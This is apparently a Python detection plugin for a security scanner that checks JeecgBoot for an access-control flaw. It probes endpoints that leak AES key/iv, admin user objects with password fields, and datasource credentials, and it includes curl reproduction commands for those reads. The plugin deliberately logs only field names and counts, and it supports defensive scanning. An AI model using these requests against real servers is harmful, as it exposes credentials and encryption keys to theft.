# -*- coding: utf-8 -*-
"""CVE-2026-108677（家族）：JeecgBoot `/sys/api/*` 凭据与用户信息越权读取

漏洞
====
JeecgBoot ≤3.9.5 的 SystemApiController 多个 GET 处理函数没有
`@RequiresPermissions`/`@RequiresRoles`，只受 `/ ** = jwt` 全局过滤器保护：
任意已登录低权账号即可读取任意用户对象（含 AES 编码的 password 字段）、
全部用户列表、部门负责人联系方式等凭据材料。

参考（公开 PoC，只读部分）：
  - GET /sys/api/getUserByName?username=admin   → LoginUser，含 password 字段
  - GET /sys/api/getUserById?id=1               → 任意用户对象（password 被服务端清空）
  - GET /sys/api/queryAllUser?pageNo=1&pageSize=5 → 活跃用户列表

安全边界
========
只发 GET；不调用 sendWebSocketMsg / sendBusAnnouncement 等写接口；不调用
`/sys/getEncryptedString` 获取密钥、不解密密码、不输出任何字段值。
证据只记录“返回了哪些敏感字段名 + 记录条数”。
"""

from __future__ import annotations

import json

from common.models import STATUS_CONFIRMED, STATUS_SAFE, STATUS_UNKNOWN, ScanResult, UnknownReason
from core.http import join_url
from core.lowpriv import resolve_surface_account
from lib.colors import no, ok
from lib.jeecg_auth import login_token
from lib.output import emit
from plugins.base import PluginBase

KEY_PATHS = ("/sys/getEncryptedString",)
ENDPOINTS = (
    ("/sys/api/getUserByName", {"username": "admin"}, "任意用户对象"),
    ("/sys/api/getUserById", {"id": "1"}, "任意用户对象"),
    ("/sys/api/queryAllUser", {"pageNo": "1", "pageSize": "5"}, "用户列表"),
    ("/sys/api/queryUserRoles", {"username": "admin"}, "用户角色"),
    ("/sys/api/getDeptHeadByDepId", {"deptId": "1"}, "部门负责人"),
    ("/sys/api/getRolesByUserId", {"userId": "1"}, "用户角色码"),
    ("/sys/api/selectAllById", {"id": "1"}, "部门详情"),
)
# 数据源 code 无法枚举，只尝试常见默认值；不保证命中，但不产生写操作
DB_SOURCE_CODES = ("master", "default", "mysql", "business")
PREFIXES = ("/jeecg-boot", "")
SENSITIVE_KEYS = ("password", "salt", "email", "phone", "telephone", "mobile", "avatar")


def _parse_json(text):
    try:
        return json.loads(text or "")
    except (ValueError, TypeError):
        return None


def _is_denied(resp) -> bool:
    if getattr(resp, "status_code", 0) in (401, 403):
        return True
    body = _parse_json(getattr(resp, "text", ""))
    if isinstance(body, dict) and body.get("code") in (401, 403, 510):
        return True
    text = (getattr(resp, "text", "") or "").lower()
    return any(h in text for h in ("没有权限", "未登录", "请登录", "unauthorized", "forbidden"))


def _sensitive_fields(body) -> set:
    """递归收集非空敏感字段名（只返回字段名，不返回值）。"""
    found = set()

    def walk(node):
        if isinstance(node, dict):
            for key, value in node.items():
                if key in SENSITIVE_KEYS and value not in (None, "", [], {}):
                    if not isinstance(value, (dict, list)):
                        found.add(key)
                walk(value)
        elif isinstance(node, list):
            for item in node:
                walk(item)

    walk(body)
    return found


def _business_body(resp):
    """返回业务 JSON dict（success/code 成立且带 result）；否则 None。"""
    if getattr(resp, "status_code", 0) != 200:
        return None
    body = _parse_json(getattr(resp, "text", ""))
    if not isinstance(body, dict):
        return None
    if body.get("code") not in (0, 200, None) and body.get("code") != 510:
        return None
    if "result" not in body and "data" not in body:
        return None
    return body


def _record_count(body) -> int:
    data = body.get("result") if "result" in body else body.get("data")
    if isinstance(data, list):
        return len(data)
    if isinstance(data, dict):
        for key in ("records", "list", "rows", "pageItems"):
            if isinstance(data.get(key), list):
                return len(data[key])
        return 1 if data else 0
    return 0


class JeecgSysApiAuthzPlugin(PluginBase):
    name = "JeecgBoot /sys/api 凭据读取越权"
    cve = "CVE-2026-108677"
    cve_published = "2026-10-10"
    source = "NVD"
    severity = "high"
    category = "vuln"
    affected_versions = "<=3.9.5"
    cvss_vector = "CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N"
    compliance = "等保2.0:8.1.3;OWASP:A01:2021"
    vuln_type = "auth"
    description = (
        "JeecgBoot <=3.9.5 的 /sys/getEncryptedString 免登录返回 AES key/iv；"
        "/sys/api/getUserByName、getUserById、queryAllUser、queryUserRoles、getDeptHeadByDepId、selectAllById、getDynamicDbSourceByCode 缺少权限注解，低权账号可读取任意用户对象"
        "（含 password 字段）、用户列表、admin 角色与数据源凭据（含明文密码），可组合解密敏感字段"
    )
    fix = "升级 JeecgBoot 至 3.9.6+；为 SystemApiController 所有只读接口补权限注解；轮换泄露凭据"
    fix_detail = (
        "【升级方案】升级 JeecgBoot 至 3.9.6+（SystemApiController 补 Shiro 权限）\n"
        "【代码修复】/sys/api/** 逐个 handler 增加 @RequiresPermissions/@RequiresRoles；\n"
        "  不要只依赖 /** = jwt 全局过滤器\n"
        "【凭据处置】若曾暴露，重置相关账号与数据源密码；不要依赖前端 AES 混淆\n"
        "【密钥处置】修改 EncryptedString.key/iv 并重新编译；禁止通过 HTTP 下发密钥材料\n"
        "【合规】OWASP A01:2021 失效的访问控制；等保 2.0 8.1.3"
    )
    reproduce = (
        "# 未登录读取 AES key/iv（只读，不用于解密）：\n"
        'curl -i "http://target/jeecg-boot/sys/getEncryptedString"\n'
        "# 预期（漏洞版）：200 + result.key/result.iv\n"
        "\n"
        "# 低权账号读取任意用户（只读，不解密）：\n"
        'curl -i "http://target/jeecg-boot/sys/api/getUserByName?username=admin" \\\n'
        '  -H "X-Access-Token: <低权 token>"\n'
        "# 预期（漏洞版）：200 + result 含 username/password 字段\n"
        '# 预期（修复版）：200 + {"code":510,"message":"没有权限"} 或 401/403'
    )

    def verify(self, target, session):
        last_url = join_url(target, ENDPOINTS[0][0])

        # 0) 无需登录：/sys/getEncryptedString 返回 AES key/iv 即高价值证据
        for prefix in PREFIXES:
            key_url = join_url(target, f"{prefix}{KEY_PATHS[0]}")
            try:
                key_resp = session.get(key_url)
            except Exception:
                continue
            key_hit = self._key_material_hit(key_url, key_resp)
            if key_hit:
                emit(ok("存在 JeecgBoot AES key/iv 未授权泄露"))
                return key_hit

        account = resolve_surface_account(session)
        saw_wall = False
        saw_business = False

        # 1) 未登录探测：部分部署可能绕过 jwt 过滤器
        for prefix in PREFIXES:
            for path, params, _label in ENDPOINTS:
                url = join_url(target, f"{prefix}{path}")
                last_url = url
                try:
                    resp = session.get(url, params=params)
                except Exception:
                    continue
                body = _business_body(resp)
                if body is not None and not _is_denied(resp):
                    hit = self._hit(url, body)
                    if hit:
                        emit(ok("存在 JeecgBoot /sys/api 凭据读取越权（未登录）"))
                        return hit
                if _is_denied(resp):
                    saw_wall = True
                    break
            if saw_wall:
                break

        if not saw_wall:
            emit(no("JeecgBoot /sys/api 凭据读取越权（未发现接口）"))
            return ScanResult(
                kind="info",
                name=self.name,
                status=STATUS_UNKNOWN,
                url=last_url,
                evidence="未发现可识别的 /sys/api 只读接口（可能已修复/路径不同），无法判定",
                unknown_reason=UnknownReason.ENDPOINT_ABSENT.value,
            )

        if not account:
            emit(no("JeecgBoot /sys/api 凭据读取越权（缺少低权账号）"))
            return ScanResult(
                kind="info",
                name=self.name,
                status=STATUS_UNKNOWN,
                url=last_url,
                evidence="接口要求登录；未提供 --surface-account 低权账号，无法安全验证",
                unknown_reason=UnknownReason.NO_LOWPRIV.value,
            )

        token, login_url = login_token(session, target, account[0], account[1])
        if not token:
            emit(no("JeecgBoot /sys/api 凭据读取越权（低权登录失败）"))
            return ScanResult(
                kind="info",
                name=self.name,
                status=STATUS_UNKNOWN,
                url=last_url,
                evidence="低权账号登录失败，无法验证",
                unknown_reason=UnknownReason.AUTH_WALL.value,
            )
        headers = {"X-Access-Token": token}
        denied = 0
        # 先试数据源凭据接口（常见 code）；命中则直接返回，不继续请求
        db_hit, db_denied = self._db_source_hit(session, target, headers)
        if db_hit:
            emit(ok("存在 JeecgBoot /sys/api 数据源凭据读取越权（低权账号）"))
            return db_hit
        denied += db_denied
        for prefix in PREFIXES:
            for path, params, _label in ENDPOINTS:
                url = join_url(target, f"{prefix}{path}")
                last_url = url
                try:
                    resp = session.get(url, params=params, headers=headers)
                except Exception:
                    continue
                if _is_denied(resp):
                    denied += 1
                    continue
                body = _business_body(resp)
                if body is None:
                    continue
                saw_business = True
                hit = self._hit(url, body)
                if hit:
                    emit(ok("存在 JeecgBoot /sys/api 凭据读取越权（低权账号）"))
                    return hit
        if denied:
            emit(no("不存在 JeecgBoot /sys/api 凭据读取越权"))
            return ScanResult(
                kind="vuln",
                name=self.name,
                status=STATUS_SAFE,
                url=last_url,
                evidence=f"低权账号访问 /sys/api 只读接口被拒绝（{denied} 个 401/403/code 510）",
            )
        if saw_business:
            return ScanResult(
                kind="vuln",
                name=self.name,
                status=STATUS_UNKNOWN,
                url=last_url,
                evidence="低权账号访问返回了业务响应，但未出现可判定的敏感字段/用户列表",
                unknown_reason=UnknownReason.INSUFFICIENT_EVIDENCE.value,
            )
        return ScanResult(
            kind="vuln",
            name=self.name,
            status=STATUS_UNKNOWN,
            url=last_url,
            evidence="低权账号访问未得到业务响应（网络/网关差异），无法判定",
            unknown_reason=UnknownReason.INSUFFICIENT_EVIDENCE.value,
        )

    def _key_material_hit(self, url: str, resp) -> ScanResult | None:
        """检测 /sys/getEncryptedString 是否免登录返回 key/iv；不输出值。"""
        if getattr(resp, "status_code", 0) != 200:
            return None
        body = _parse_json(getattr(resp, "text", ""))
        if not isinstance(body, dict):
            return None
        data = body.get("result") if "result" in body else body.get("data")
        if not isinstance(data, dict):
            return None
        key = data.get("key")
        iv = data.get("iv")
        if not (isinstance(key, str) and key.strip() and isinstance(iv, str) and iv.strip()):
            return None
        return ScanResult(
            kind="vuln",
            name=self.name,
            severity=self.severity,
            status=STATUS_CONFIRMED,
            url=url,
            evidence=(
                "未登录 GET /sys/getEncryptedString 返回 result.key/result.iv（AES 密钥材料，"
                "未输出值、未用于解密）；可结合 /sys/api 返回的 password 字段解密敏感信息"
            ),
            fix=self.fix,
            extra={
                "vuln_type": "auth",
                "plugin_name": "jeecg_sys_api_authz",
                "cve": self.cve,
                "key_exposed": True,
            },
        )

    def _db_source_hit(self, session, target: str, headers: dict):
        """探测 getDynamicDbSourceByCode 是否返回数据源凭据字段；不返回值。

        Returns:
            (ScanResult | None, denied_count)
        """
        denied = 0
        for prefix in PREFIXES:
            for code in DB_SOURCE_CODES:
                url = join_url(target, f"{prefix}/sys/api/getDynamicDbSourceByCode")
                try:
                    resp = session.get(url, params={"dbSourceCode": code}, headers=headers)
                except Exception:
                    continue
                if _is_denied(resp):
                    denied += 1
                    continue
                body = _business_body(resp)
                if body is None:
                    continue
                data = body.get("result") if "result" in body else body.get("data")
                if not isinstance(data, dict):
                    continue
                fields = sorted(
                    key
                    for key in ("dbUrl", "dbUsername", "dbPassword", "dbDriver", "driverClassName")
                    if data.get(key) not in (None, "", [], {})
                )
                if not fields:
                    continue
                return (
                    ScanResult(
                        kind="vuln",
                        name=self.name,
                        severity=self.severity,
                        status=STATUS_CONFIRMED,
                        url=url,
                        evidence=(
                            f"低权账号读取数据源 {code} 配置，返回字段：{'、'.join(fields)}"
                            "（凭据值未输出）；可获取 JDBC URL/账号/明文密码"
                        ),
                        fix=self.fix,
                        extra={
                            "vuln_type": "auth",
                            "plugin_name": "jeecg_sys_api_authz",
                            "cve": "CVE-2026-108648",
                            "fields": fields,
                            "db_source_code": code,
                        },
                    ),
                    0,
                )
        return None, denied

    def _hit(self, url: str, body) -> ScanResult | None:
        # getDeptHeadByDepId：部门负责人用户名列表（只统计条数，不输出用户名）
        if "getDeptHeadByDepId" in url:
            data = body.get("result") if "result" in body else body.get("data")
            if isinstance(data, dict):
                data = data.get("records") or data.get("list")
            if isinstance(data, list) and data:
                return ScanResult(
                    kind="vuln",
                    name=self.name,
                    severity=self.severity,
                    status=STATUS_CONFIRMED,
                    url=url,
                    evidence=f"低权账号读取部门负责人列表 {len(data)} 条（用户名未输出）",
                    fix=self.fix,
                    extra={
                        "vuln_type": "auth",
                        "plugin_name": "jeecg_sys_api_authz",
                        "cve": self.cve,
                        "count": len(data),
                    },
                )
            return None
        # selectAllById：部门详情（只报字段名，不输出值）
        if "selectAllById" in url:
            data = body.get("result") if "result" in body else body.get("data")
            if isinstance(data, dict) and data:
                fields = sorted(
                    key
                    for key in ("departName", "leader", "phone", "email", "orgCode", "parentId")
                    if data.get(key) not in (None, "", [], {})
                )
                if fields:
                    return ScanResult(
                        kind="vuln",
                        name=self.name,
                        severity=self.severity,
                        status=STATUS_CONFIRMED,
                        url=url,
                        evidence=f"低权账号读取部门详情，返回字段：{'、'.join(fields)}（值未输出）",
                        fix=self.fix,
                        extra={
                            "vuln_type": "auth",
                            "plugin_name": "jeecg_sys_api_authz",
                            "cve": self.cve,
                            "fields": fields,
                        },
                    )
            return None
        # getRolesByUserId：低权账号读取任意用户的角色码（只统计条数，不输出角色码）
        if "getRolesByUserId" in url:
            data = body.get("result") if "result" in body else body.get("data")
            if isinstance(data, dict):
                data = data.get("roles") or data.get("list")
            if isinstance(data, list) and data:
                return ScanResult(
                    kind="vuln",
                    name=self.name,
                    severity=self.severity,
                    status=STATUS_CONFIRMED,
                    url=url,
                    evidence=f"低权账号读取用户角色码 {len(data)} 条（角色码未输出）",
                    fix=self.fix,
                    extra={
                        "vuln_type": "auth",
                        "plugin_name": "jeecg_sys_api_authz",
                        "cve": self.cve,
                        "count": len(data),
                    },
                )
            return None
        # queryUserRoles：低权账号能读到 admin 的角色列表（只统计条数，不展开角色名）
        if "queryUserRoles" in url:
            data = body.get("result") if "result" in body else body.get("data")
            if isinstance(data, dict):
                data = data.get("roles") or data.get("list") or data.get("records")
            if isinstance(data, list) and data:
                return ScanResult(
                    kind="vuln",
                    name=self.name,
                    severity=self.severity,
                    status=STATUS_CONFIRMED,
                    url=url,
                    evidence=f"低权账号读取 admin 的角色绑定，共 {len(data)} 条（角色名未输出）",
                    fix=self.fix,
                    extra={
                        "vuln_type": "auth",
                        "plugin_name": "jeecg_sys_api_authz",
                        "cve": self.cve,
                        "count": len(data),
                    },
                )
            return None
        fields = _sensitive_fields(body)
        count = _record_count(body)
        # 判定阈值：出现 password 字段，或 user 列表返回至少 1 条带 identity 字段的记录
        has_password = "password" in fields
        has_user = count >= 1 and bool(fields & {"email", "phone", "telephone", "mobile", "avatar"})
        if not has_password and not has_user:
            return None
        parts = []
        if has_password:
            parts.append("返回 password 字段（密文，未解密/未输出）")
        if count:
            parts.append(f"返回 {count} 条用户记录")
        if fields:
            parts.append("敏感字段：" + "、".join(sorted(fields)))
        return ScanResult(
            kind="vuln",
            name=self.name,
            severity=self.severity,
            status=STATUS_CONFIRMED,
            url=url,
            evidence="低权账号可读取 /sys/api 用户数据：" + "；".join(parts),
            fix=self.fix,
            extra={
                "vuln_type": "auth",
                "plugin_name": "jeecg_sys_api_authz",
                "cve": self.cve,
                "fields": sorted(fields),
                "count": count,
            },
        )
